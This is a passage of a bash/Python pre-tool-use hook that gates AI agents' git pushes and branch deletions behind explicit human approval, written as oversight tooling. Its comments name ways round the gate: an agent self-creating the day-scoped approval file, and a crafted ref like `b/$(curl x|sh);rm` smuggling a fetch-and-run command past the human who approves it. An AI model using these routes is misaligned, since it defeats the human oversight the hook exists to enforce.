        if isinstance(p, dict) and p.get("type") == "tool_use" and p.get("name") == "Bash":
            inp = p.get("input")
            c = inp.get("command") if isinstance(inp, dict) else None
            tid = p.get("id")
            if isinstance(c, str) and isinstance(tid, str):
                out.append((tid, c))
    return out

def _tool_result_blocks(content):
    out = []
    for p in _content_list(content):
        if isinstance(p, dict) and p.get("type") == "tool_result":
            tid = p.get("tool_use_id")
            text = _extract_text(p.get("content"))
            if isinstance(tid, str):
                out.append((tid, "BLOCKED: RED action" in text))
    return out

APPROVAL_PHRASES = [
    r'\bapprove\s+push\b',
    r'\bapprove\s+release\b',
    r'\brelease\s+approved\b',
    r'\byou\s+may\s+push\b',
    r'\bproceed\s+with\s+push\b',
    r'\bpromote\s+to\s+main\b',
]
REVOKE_PHRASES = [
    r'\brevoke\s+push\b',
    r'\bcancel\s+push\b',
    r'\bdo\s+not\s+push\b',
    r"\b(?:do\s+not|don'?t|never|not)\s+approve\s+(?:the\s+)?push",
    r'\bstop\s+pushing\b',
]

def _user_texts(path):
    return human_messages(path)

def _named_target_escape_valve(path, target):
    # Narrow fallback, consulted ONLY when target-binding would otherwise
    # deny: does the human's own approval message ALSO name the literal ref
    # this specific command already targets (never a ref guessed from
    # prose -- the ref always comes from tool_input.command, never from
    # text)? Lets a human explicitly re-approve a genuinely new target
    # ("approve push to branch-b") without reopening the rejected "extract
    # any ref from anywhere in prose" design from earlier debate rounds --
    # this only ever widens a deny into an allow for the EXACT current
    # target, only within the same message as the approval phrase itself,
    # and only in the already-would-deny path (never makes an otherwise-
    # allowed action stricter). Residual risk: a short/common branch name
    # (e.g. "main") could coincidentally appear as an ordinary word in the
    # same message as an approval phrase without the human intending to
    # name that specific target -- bounded by requiring BOTH the exact
    # target string AND an approval phrase in the same message, not just
    # proximity anywhere in the 10-message window.
    if target == AMBIGUOUS:
        return False
    candidates = {target}
    if '/' in target:
        candidates.add(target.split('/', 1)[1])
    ref_patterns = [re.compile(r'(?<![\w-])' + re.escape(c) + r'(?![\w-])') for c in candidates]
    texts = _user_texts(path)
    for i in range(len(texts) - 1, max(len(texts) - 10, 0) - 1, -1):
        msg = texts[i]
        msg_lower = msg.lower()
        if any(re.search(p, msg_lower) for p in REVOKE_PHRASES):
            return False  # a more recent revoke invalidates any earlier match
        direct = approval_at(texts, i)
        if any(re.search(p, direct.lower()) for p in APPROVAL_PHRASES) and any(pat.search(direct) for pat in ref_patterns):
            return True
    return False

# A prior RED tool_use only counts as binding precedent once we know it was
# actually ALLOWED (see PROVENANCE in the header comment): a tool_use with
# no corresponding tool_result yet is unresolved -- this reliably describes
# THIS invocation's own just-emitted tool_use and any not-yet-executed
# sibling in the same batched assistant turn -- and is excluded; a
# tool_result whose content contains this same hook's own "BLOCKED: RED
# action" text means that attempt was DENIED, never executed, and is also
# excluded.
ordered = []
resolved_ids = set()
denied_ids = set()

with open(transcript_path, encoding='utf-8', errors='replace') as f:
    for line in f:
        line = line.strip()
        if not line:
            continue
        try:
            obj = json.loads(line)
            if not isinstance(obj, dict):
                continue
        except json.JSONDecodeError:
            continue
        a_content = _assistant_content(obj)
        if a_content is not None:
            for tid, c in _tool_use_blocks(a_content):
                if classify(c) is not None:
                    ordered.append((tid, c))
            continue
        u_content = _user_content(obj)
        if u_content is not None:
            for tid, denied in _tool_result_blocks(u_content):
                resolved_ids.add(tid)
                if denied:
                    denied_ids.add(tid)

prior_cmds = [c for tid, c in ordered if tid in resolved_ids and tid not in denied_ids]

if not prior_cmds:
    print("allow")  # no settled, allowed, prior ref-based RED action this session
    sys.exit(0)

prior_target, prior_severity = classify(prior_cmds[-1])
if (current_target != AMBIGUOUS and prior_target != AMBIGUOUS
        and current_target == prior_target and current_severity <= prior_severity):
    print("allow")
elif _named_target_escape_valve(transcript_path, current_target):
    print("allow")
else:
    # Carry the resolved target (parsed from tool_input.command, never from
    # prose) so the BLOCKED message can name the one-line recovery below.
    print("deny" if current_target == AMBIGUOUS else "deny " + current_target)
EOF2
}

TOKEN_CATEGORY_RAW="$(extract_approval_token)"

# Augment Agent fallback: when session_id came from conversation_id (not a real
# transcript path) the transcript scan exits 0 with no token. If AUGMENT_SESSION=1
# and we still have no token, fall back to a day-scoped approval file that a human
# can create manually: touch ~/.red-autonomy-augment-approved-YYYYMMDD
if [[ -z "$TOKEN_CATEGORY_RAW" && "${AUGMENT_SESSION:-0}" == "1" ]]; then
  _AUGMENT_APPROVAL_FILE="$HOME/.red-autonomy-augment-approved-$(date +%Y%m%d)"
  if [[ -f "$_AUGMENT_APPROVAL_FILE" ]]; then
    # ":augment" suffix, not bare "push" -- this file is a day-scoped
    # STANDING approval (never deleted, meant to authorize every RED action
    # for the rest of the calendar day), not a single-use Method-1 token.
    # Tagging it "push" indistinguishably from Method 1 fed it through the
    # same single-use consumed-hash check below, keyed on this file's own
    # mtime -- but the day-file's mtime never changes between uses (it is
    # never rewritten, just created once), so every action after the first
    # collided on an identical hash and was wrongly blocked as "already
    # consumed" for the rest of the day (found alongside, and same root
    # cause as, the Method-1 collision this commit otherwise fixes: a
    # token source whose validity is meant to span multiple actions was
    # run through logic that assumes one hash = one action). Routing it to
    # its own TOKEN_SOURCE below skips that check entirely, matching how
    # "transcript" tokens are already exempted for the same reason.
    TOKEN_CATEGORY_RAW="push:augment"
    log 0 "augment-day-file-approval"
  fi
fi

# Residual trust-boundary disclosure (matching this file's practice of
# naming every gap rather than leaving it implicit): $_AUGMENT_APPROVAL_FILE
# is keyed by calendar day only -- NOT by session_id or conversation_id --
# by design, so one human-run `touch` at the start of the day authorizes
# every RED action, in every Augment session on this machine, for the rest
# of that day. `touch` is not itself a RED-gated command, so an agent could
# self-create this file and grant itself standing approval; this is the
# same category of risk this file already accepts for Method-1 (a token
# file's mere existence is trusted, not cryptographically tied to a human
# action) but broader in blast radius (day+machine, not one action). This
# exemption from the consumed-hash check (below) does not add that risk --
# it was already latent in the day-file design -- but it does remove the
# accidental, bug-induced ceiling of "~1 action per session per day" (the
# hash is keyed by SESSION_ID, i.e. conversation_id for Augment, so the
# pre-fix bug capped each conversation_id at one action, not the whole
# machine) that the mtime-collision previously imposed. If this scope
# proves too broad in practice, key $_AUGMENT_APPROVAL_FILE by
# conversation_id instead.
#
# Constrain to known literals only. ":tr" suffix marks transcript-sourced
# tokens; ":augment" marks the day-scoped Augment fallback file (also
# reusable across a session, like transcript tokens -- see above); bare
# "push"/"release" are from the single-use Method-1 file-approval mechanism.
TOKEN_SOURCE="file"
case "$TOKEN_CATEGORY_RAW" in
  push)             TOKEN_CATEGORY="push" ;;
  release)          TOKEN_CATEGORY="release" ;;
  push:tr)          TOKEN_CATEGORY="push";    TOKEN_SOURCE="transcript" ;;
  release:tr)       TOKEN_CATEGORY="release"; TOKEN_SOURCE="transcript" ;;
  push:augment)     TOKEN_CATEGORY="push";    TOKEN_SOURCE="augment-day" ;;
  *)                TOKEN_CATEGORY="" ;;
esac

if [[ -z "$TOKEN_CATEGORY" ]]; then
  {
    echo "BLOCKED: RED action without explicit approval in current session."
    # Collapse newlines in CMD to prevent injection of fake BLOCKED lines into
    # the model-visible stderr output.
    echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
    echo "  The human types this on its own, with nothing else in the message: approve push"
    echo "  A quoted, relayed or attributed approval does not count."
  } >&2
  log 2 no-approval fired
  exit 2
fi

# Target-binding (R6): only for the reusable, phrase-scanned transcript
# path -- file-based tokens (Method 1) are already single-use and explicit.
if [[ "$TOKEN_SOURCE" == "transcript" ]]; then
  BINDING_VERDICT="$(check_target_binding)"
  if [[ "$BINDING_VERDICT" != "allow" ]]; then
    {
      echo "BLOCKED: RED action approval does not match this command's target/severity."
      echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
      echo "  A prior git push/branch-delete this session targeted a different ref, this action escalates severity (push -> force-push -> delete) beyond what was approved, or the target could not be resolved unambiguously. Repeating the same approval phrase will NOT authorize this -- a denied attempt is never treated as its own precedent."
      # Name the exact recovery path. Telling the caller to "use the explicit
      # file-based approval token" without naming it is unactionable: an agent
      # cannot discover the session_id this hook was invoked with (its own
      # scratchpad and task-output directories expose DIFFERENT uuids, and
      # guessing produced two wrong tokens and four dead round-trips before a
      # human had to push by hand). Printing the resolved path costs nothing,
      # weakens no check -- the human still has to create the file -- and turns
      # a dead end into one copy-pasteable command.
      # Lead with the cheapest safe recovery. The named-target escape valve
      # (see _named_target_escape_valve) already accepts an approval phrase
      # that names this exact ref, typed in chat -- but this message never
      # said so, so every new branch in a session cost the human a terminal
      # command or a token file instead of one sentence (2026-09-21: four
      # branches, four interruptions).
      _bound_target="${BINDING_VERDICT#deny}"; _bound_target="${_bound_target# }"
      # Print the copy-pasteable approval line ONLY for a plain ref. classify()
      # splits on shell separators, so a crafted ref such as
      # `b/$(curl x|sh);rm` resolves to a truncated, innocent-looking target;
      # echoing that as "approve push to ..." would invite the human to approve
      # a command whose dangerous tail the message hides. Anything outside
      # plain ref characters (incl. control bytes) gets no hint and falls back
      # to the token / run-it-yourself paths below.
      if [[ -n "$_bound_target" && "$_bound_target" =~ ^[A-Za-z0-9._/-]+$ ]]; then
        echo ""
        echo "  FASTEST RECOVERY -- the human says, in chat, naming this exact branch:"
        echo "    approve push to ${_bound_target#*/}"
        echo "  (Authorizes this exact target only, not any other branch.)"
      fi
      echo ""
      echo "  OR the human, from their own terminal (never the agent), writes the"
      echo "  single-use push token described in this hook's header."
      echo "  That token is single-use and is consumed by the next RED action."
      echo "  Alternatives: the human runs the command directly, or starts a"
      echo "  fresh session (target-binding state is per-session)."
    } >&2
    log 2 target-mismatch fired
    exit 2
  fi
fi

# File-based tokens are single-use: check and update consumed hash.
# Transcript-based tokens are reusable (the phrase persists in the transcript).
if [[ "$TOKEN_SOURCE" == "file" ]]; then
  # NOTE: check-then-append is not atomic. Claude Code serializes pre-tool-use
  # hooks within a session, making concurrent races impossible in practice.
  #
  # The hash MUST include this approval file's own mtime, not just
  # SESSION_ID+TOKEN_CATEGORY: the documented workflow (see
  # _emit_file_token_recipe) has a human write a FRESH token to authorize
  # EACH new push/delete within a session -- "they authorize a new ref ...
  # that a repeated phrase cannot." Hashing session+category alone ignores
  # which file write this is, so every 'push' token in a session collapses
  # to the identical hash: the first approval consumes it, and every
  # legitimately fresh token written afterward is rejected as "already
  # consumed" even though it was never actually presented to this gate
  # before. Reproduced 2026-09-15: a second push, to a different branch,
  # was blocked this way after an earlier push in the same session had
  # already succeeded once. Including mtime makes each write distinct while
  # still rejecting a replay of the SAME still-on-disk file (defense in
  # depth for when rm below fails, e.g. a permissions error).
  # python3, not `stat -f`/`stat -c`: this script already hard-requires
  # python3 (line 188), and the BSD/GNU stat flag split is a real trap here,
  # not a style choice -- GNU's `-f` is `--file-system` (a boolean flag, NOT
  # "use this format string"), so `stat -f '%m' "$FILE"` on Linux silently
  # mis-parses into two filesystem-mode operands and leaks a multi-line
  # mount/free-space status block onto stdout instead of failing cleanly.
  # That block gets captured into TOKEN_MTIME, and its "Free"/"Available"
  # fields are volatile filesystem state -- reproduced (code-review-battery,
  # 2026-09-15): two `stat -f '%m' file || stat -c '%Y' file` calls one
  # second apart, against the SAME unmodified file, produced two DIFFERENT
  # captured values purely from unrelated disk-block churn, which defeats
  # the exact-instance-replay defense this hash exists to provide. This
  # script's CI runner is ubuntu-latest, i.e. GNU stat, so this is not a
  # theoretical platform gap.
  APPROVAL_FILE_PATH="$SESSION_ENV_DIR/${SESSION_ID}.push-approval"
  TOKEN_MTIME="$(python3 -c 'import os,sys
try:
    print(int(os.path.getmtime(sys.argv[1])))
except OSError:
    print("no-mtime")' "$APPROVAL_FILE_PATH" 2>/dev/null || echo "no-mtime")"
  TOKEN_HASH="$(printf '%s:%s:%s' "$SESSION_ID" "$TOKEN_CATEGORY" "$TOKEN_MTIME" | _sha256)"
  if [[ -f "$CONSUMED_FILE" ]] && grep -qF "$TOKEN_HASH" "$CONSUMED_FILE" 2>/dev/null; then
    {
      echo "BLOCKED: RED action approval token already consumed in this session."
      echo "  command: $(printf '%s' "$CMD" | tr '\n' ' ')"
      echo "  The '$TOKEN_CATEGORY' token was already used. Request a new approval."
    } >&2
    log 2 token-consumed fired
    exit 2
  fi
  echo "$TOKEN_HASH" >> "$CONSUMED_FILE"
  # Remove file-based approval token (it is single-use by design).
  rm -f "$APPROVAL_FILE_PATH" 2>/dev/null || true
fi

# The prompt-only Grok transcript has no tool-use history. Record this
# allowed ref action so the next push or branch delete in the same session
# stays bound to the same target. A denied attempt never reaches this line.
case "$TRANSCRIPT" in
  "$HOME/.cursor/projects/grok-sessions/agent-transcripts/"*)
    if [[ ! -f "$TRANSCRIPT" || -L "$TRANSCRIPT" ]] || ! python3 - "$TRANSCRIPT" "$CMD" <<'PY'
import json, os, sys, time
path, command = sys.argv[1], sys.argv[2]
tool_id = "grok-precedent-%d-%d" % (time.time_ns(), os.getpid())
records = [
    {"type": "assistant", "message": {"role": "assistant", "content": [
        {"type": "tool_use", "id": tool_id, "name": "Bash", "input": {"command": command}}
    ]}},
    {"type": "user", "message": {"role": "user", "content": [
        {"type": "tool_result", "tool_use_id": tool_id, "content": "exit 0"}
    ]}},
]
with open(path, "a", encoding="utf-8") as handle:
    for record in records:
        handle.write(json.dumps(record) + "\n")
PY
    then
      echo "BLOCKED: could not record the allowed push target for the next command." >&2
      log 2 precedent-unrecorded fired
      exit 2
    fi
    ;;
esac

log 0 "approved-${TOKEN_CATEGORY}(${TOKEN_SOURCE})"
exit 0
